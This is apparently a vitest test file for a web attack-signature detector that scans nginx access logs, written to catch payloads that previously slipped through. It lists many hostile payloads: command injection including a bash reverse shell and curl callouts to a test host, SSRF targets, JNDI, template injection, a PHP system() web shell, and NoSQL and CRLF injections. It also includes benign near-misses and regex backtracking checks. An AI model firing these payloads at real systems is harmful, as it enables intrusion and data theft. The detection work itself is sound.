import { describe, expect, it } from 'vitest';
import { parseNginxAccessLine } from '../../parsers/nginx-access-log.parser';
import { MAX_MATCHED_LENGTH, normaliseRequestText } from '../../signatures/normalise';
import { SIGNATURE_FAMILIES } from '../../signatures/signature-families.constants';
import type { AttackCategory } from '../../signatures/signature.types';
import { detectAttackSignatures } from '../attack-signature.detector';

/** Attack shapes that reached the application without a single alert before 2026-12-10, and their near-misses. */

const BROWSER =
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36';

function categories(path: string, userAgent = BROWSER, referer = '-'): AttackCategory[] {
  const line = parseNginxAccessLine(
    `192.0.2.7 - - [10/Dec/2026:13:45:01 +0000] "GET ${path} HTTP/1.1" 200 1 "${referer}" "${userAgent}" crawler= verdict=none`,
  );
  if (line === null) throw new Error(`the test line did not parse: ${path}`);
  const finding = detectAttackSignatures(line);
  return (finding?.evidence as { categories?: AttackCategory[] } | undefined)?.categories ?? [];
}

const q = (value: string): string => `/api/v1/x?q=${encodeURIComponent(value)}`;
const url = (value: string): string => `/api/v1/x?url=${encodeURIComponent(value)}`;

const MISSED: Readonly<Partial<Record<AttackCategory, readonly string[]>>> = {
  'command-injection': [
    q('a & whoami'),
    q(';/usr/bin/id'),
    q('|/bin/cat /tmp/x'),
    q(';ls /'),
    q(';{cat,/tmp/x}'),
    q(';nslookup a.oast.test'),
    q('|nslookup a.oast.test'),
    q(';ping 127.0.0.1'),
    q(';curl a.oast.test'),
    q(';wget a.oast.test/x'),
    q('bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'),
    q('&& type c:\\windows\\system.ini'),
    q('|powershell -enc SQBFAFgA'),
    q('& cmd.exe /c dir'),
    q('$(echo a)'),
    q('$(nslookup a.oast.test)'),
    q('`nslookup a.oast.test`'),
  ],
  ssrf: [
    url('http://0251.0376.0251.0376/'),
    url('http://0xa9.0xfe.0xa9.0xfe/'),
    url('http://169.254.43518/'),
    url('http://0/'),
    url('http://0177.0.0.1/'),
    url('http://0x7f.0.0.1/'),
    url('//127.0.0.1:6379/'),
    url('http://example.com@127.0.0.1/'),
    url('http://auth-service:4001/'),
    url('http://claw-redis:6379/'),
    url('http://pg-auth:5432/'),
    url('http://host.docker.internal:2375/'),
    url('http://kubernetes.default.svc/'),
    url('http://192.0.0.192/latest/'),
    url('ldap://127.0.0.1/'),
    url('jar:http://127.0.0.1!/'),
    url('netdoc:///tmp/x'),
  ],
  jndi: [
    q('${script:javascript:1}'),
    q('${dns:address|a.oast.test}'),
    q('${url:UTF-8:http://a.oast.test}'),
    q('\\u0024\\u007bjndi:ldap://a}'),
  ],
  'template-injection': [
    q('*{7*7}'),
    q('%{7*7}'),
    q('@(7*7)'),
    q('{{config}}'),
    q('{{config.items()}}'),
    q('{{self}}'),
    q("{{request|attr('application')}}"),
    q('{% import os %}'),
    q('${T(java.lang.System).getenv()}'),
    q("<%= system('id') %>"),
    q("{system('id')}"),
    q('{$smarty.version}'),
    q('#set($x=7*7)'),
    q('(#cmd=1).(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)'),
    q("{{range.constructor('return process')()}}"),
  ],
  'php-wrapper': [
    '/i?file=zip://a.zip%23s.php',
    '/i?file=rar://a.rar',
    '/i?file=glob://*',
    '/i?file=php://stdin',
    '/i?file=data:text/plain;base64,aGVsbG8=',
    '/i?x=data:;base64,PD9waHAgcGhwaW5mbygpOw==',
    `/i?code=${encodeURIComponent('<?php system($_GET["c"]);?>')}`,
    `/i?code=${encodeURIComponent('<?=`id`?>')}`,
    `/i?x=${encodeURIComponent('eval(base64_decode($_POST[1]))')}`,
  ],
  nosql: [
    '/i?u[$nor][0]=1',
    '/i?u[$all][]=1',
    '/i?u[$expr]=1',
    '/i?u[$elemMatch]=1',
    q('{"$or":[{},{"a":"a"}]}'),
    q('{"$in":["admin"]}'),
    q('{"$eq":"admin"}'),
    q('{"$expr":{}}'),
    q('{"$function":{}}'),
    q("' || '1'=='1"),
    q("';return true;var x='"),
    q("'||this.password.match(/.*/)||'"),
    `/i?$where=${encodeURIComponent('this.a==1')}`,
  ],
  crlf: [
    '/i?a=%0d%0aX-Injected-Header:%20x',
    '/i?a=%0d%0aAccess-Control-Allow-Origin:%20*',
    '/i?a=%E5%98%8D%E5%98%8ASet-Cookie:x=1',
    '/i?a=%0d%0aBcc:%20a@b.test',
    '/i?a=%0d%0a%0d%0a<html>',
    '/%0d%0aX-Custom:1',
  ],
  'prototype-pollution': [
    `/i?${encodeURIComponent('a["__proto__"]["b"]')}=1`,
    q('{"constructor":{"prototype":{"a":1}}}'),
  ],
  'path-traversal': [
    // Look-alike dots and slashes a lax server folds into the real ones.
    '/static/%ef%bc%8e%ef%bc%8e%ef%bc%8fetc/hosts',
    '/static/%uff0e%uff0e%u2215etc/hosts',
    '/static/%%32%65%%32%65%%32%66etc/hosts',
    '/static/%25252e%25252e%25252fetc%25252fhosts',
  ],
  xss: [q('\\u003cscript\\u003e')],
};

const CASES: readonly (readonly [AttackCategory, string])[] = Object.entries(MISSED).flatMap(
  ([category, paths]) => paths.map((path) => [category as AttackCategory, path] as const),
);

/** Ordinary text that sits one step away from each new pattern. */
const NEAR_MISSES: readonly string[] = [
  // command injection
  q('fish & chips'),
  q('ping pong rules'),
  q('curl example.com tutorial'),
  q('R&D type C drive'),
  q('install node; curl and wget are included'),
  q('use `echo` in bash'),
  q('`dig` explained'),
  q('PATH=/usr/bin:/bin'),
  q('what is /dev/tcp/host/port'),
  q('how to open cmd /c'),
  q('learn powershell -help'),
  q('cats | dogs | ls'),
  '/api/v1/models?fields=name|dig|provider',
  '/api/v1/models?fields=id|ping|curl',
  '/api/v1/x?a=1&type=csv&whoami=false',
  // ssrf
  '/api/v1/preview?url=https://my-service.example.com/a',
  '/api/v1/preview?url=https://claw-ai.co/en/pricing',
  '/api/v1/preview?url=https://010.example.com/',
  '/api/v1/preview?url=https://user@example.com/',
  '/api/v1/preview?url=/en/blog/10-tips',
  '/api/v1/preview?url=https://0.example.com/',
  '/oauth/authorize?redirect_uri=http://host.docker.internal:3000/cb',
  q('kubernetes.default.svc not resolving'),
  q('ldap://directory.example.com setup'),
  // jndi
  q('${url}'),
  q('${script}'),
  q('${dns} record'),
  q('${env:PATH}'),
  q('url: utf-8 encoding'),
  // template injection
  q('{{config.name}}'),
  q('{{configuration}}'),
  q('{{self_service}}'),
  q('{% for item in items %}'),
  q('%{count} files'),
  q('<%= title %>'),
  q('#set theory'),
  q('system("ls") in python'),
  q('{system} prompt'),
  q('what is java.lang.System'),
  q('the OGNL expression language'),
  q('email me @(home)'),
  // php
  q('<?php echo $title; ?>'),
  q('what is $_GET in php'),
  q('eval and base64_decode'),
  '/i?file=report.zip',
  q('data:image/png;base64,iVBORw0KGgo='),
  '/api/v1/preview?url=https://example.com/archive.zip',
  q('zip: the format'),
  // nosql
  `/i?$where=${encodeURIComponent('price>10')}`,
  '/i?$filter=price+gt+5&$top=10&$select=name',
  q('{"price":"$5"}'),
  q("' || ' concatenation"),
  q('a || b && c'),
  q('return true; in javascript'),
  // crlf
  '/i?body=Movies%0d%0aX-Men:%20First%20Class',
  '/i?body=hello%0d%0aCc%20is%20a%20field',
  '/i?body=Access-Control-Allow-Origin%20explained',
  '/i?q=%E5%98%8D%E5%A5%BD',
  '/i?body=a%0d%0a%0d%0ab',
  // prototype pollution
  q('"__proto__" explained'),
  q('{"constructor":"Bob","prototype":"car"}'),
  // encodings
  q('C:\\users\\admin\\notes'),
  q('\\u00e9t\\u00e9'),
  '/en/search?q=%ef%bc%8e%ef%bc%8e',
];

const REAL_AGENTS: readonly string[] = [
  BROWSER,
  'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
  'Mozilla/5.0 (Linux; Android 13; Pixel 7; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/131.0 Mobile Safari/537.36 [FB_IAB/FB4A;FBAV/1.0;]',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 Instagram 300.0 (iPhone; iOS 18_1; en_US; scale=3.00)',
  'WhatsApp/2.23.20.0',
  'curl/8.5.0',
  'Wget/1.21.4',
  'node',
  'claw-health-service/1.0 (internal; +https://claw-ai.co)',
];

describe('attack shapes that used to slip through', () => {
  it.each(CASES)('finds %s in %s', (category, path) => {
    expect(categories(path)).toContain(category);
  });

  it.each(NEAR_MISSES)('leaves %s alone', (path) => {
    expect(categories(path)).toEqual([]);
  });

  it.each(REAL_AGENTS)('leaves the user agent %s alone', (userAgent) => {
    expect(categories('/en/pricing', userAgent, 'https://claw-ai.co/en?utm=a&b=1')).toEqual([]);
  });

  it('opens a JSON-style unicode escape and the look-alike dots and slashes', () => {
    expect(normaliseRequestText('\\u0024\\u007bjndi')).toBe('${jndi');
    expect(normaliseRequestText('\\x5Cu003cscript')).toBe('<script');
    expect(normaliseRequestText('%ef%bc%8e%ef%bc%8e%ef%bc%8f')).toBe('../');
    expect(normaliseRequestText('%uff0e%uff0e%u2215')).toBe('../');
  });
});

/** The start of every new pattern, repeated to the length cap: what would make a bad one backtrack. */
const HOSTILE_UNITS: readonly string[] = [
  '& ',
  '%26 ',
  '& cat ',
  ';/usr/',
  ';{cat,',
  ';nslookup a.',
  ';curl a-.',
  ';curl a.',
  'curl a.a.a.',
  ';ping 1.',
  '/dev/tcp/a',
  '/dev/tcp/a.',
  '; type ',
  '|powershell ',
  '&cmd ',
  '$(echo ',
  '`dig a.',
  '?url=//',
  '?url=http://a@',
  '?url=http://a',
  '?url=ldap://',
  '?url=http://aaaa-',
  '?url=http://claw-',
  'jar:',
  '${script:',
  '${dns:',
  '{{config',
  '{{ config ',
  '{% ',
  '{% import ',
  '{{|',
  '{{ |attr ',
  't( ',
  't(java.lang.',
  '(#a',
  '(#a ',
  '@java.lang.a',
  '<% ',
  '<%= ',
  '{ system',
  '{system( ',
  '#set( $a',
  '.constructor( ',
  '<?php ',
  '<?= ',
  '<?php system',
  'eval( ',
  'eval(base64_decode( ',
  'data:a',
  'data:;',
  '[$',
  '{ $',
  "' || ",
  "'||this.a",
  "';return ",
  '?$where=',
  '\r\n ',
  '\r\n x-',
  '\r\n\r\n ',
  '%e5%98%8d',
  '"constructor": { ',
  '__proto__"',
  '\\u00',
  '%ef%bc',
];

describe('the new patterns stay linear', () => {
  const patterns = SIGNATURE_FAMILIES.flatMap((family) => [
    ...family.patterns,
    ...(family.pathPatterns ?? []),
    ...(family.outsideSearchPatterns ?? []),
    ...(family.weakPatterns ?? []),
  ]);
  const inputs = HOSTILE_UNITS.map((unit) =>
    unit.repeat(Math.ceil(MAX_MATCHED_LENGTH / unit.length)).slice(0, MAX_MATCHED_LENGTH),
  );

  it('answers every pattern quickly on the new hostile input', () => {
    const started = performance.now();
    const slow: string[] = [];
    for (const pattern of patterns) {
      for (const input of inputs) {
        const before = performance.now();
        pattern.test(`${input}!`);
        if (performance.now() - before > 100) slow.push(pattern.source);
      }
    }
    expect(slow).toEqual([]);
    expect(performance.now() - started).toBeLessThan(10_000);
  });

  it('normalises and scans very long hostile requests quickly', () => {
    const started = performance.now();
    for (const unit of ['\\u00', '%ef%bc%8e', '\\x5cu00', ';curl a.', '{{ config ', '<?php ']) {
      const long = unit.repeat(5_000);
      categories(`/${long}?q=${long}`, long, long);
    }
    expect(performance.now() - started).toBeLessThan(5_000);
  });
});
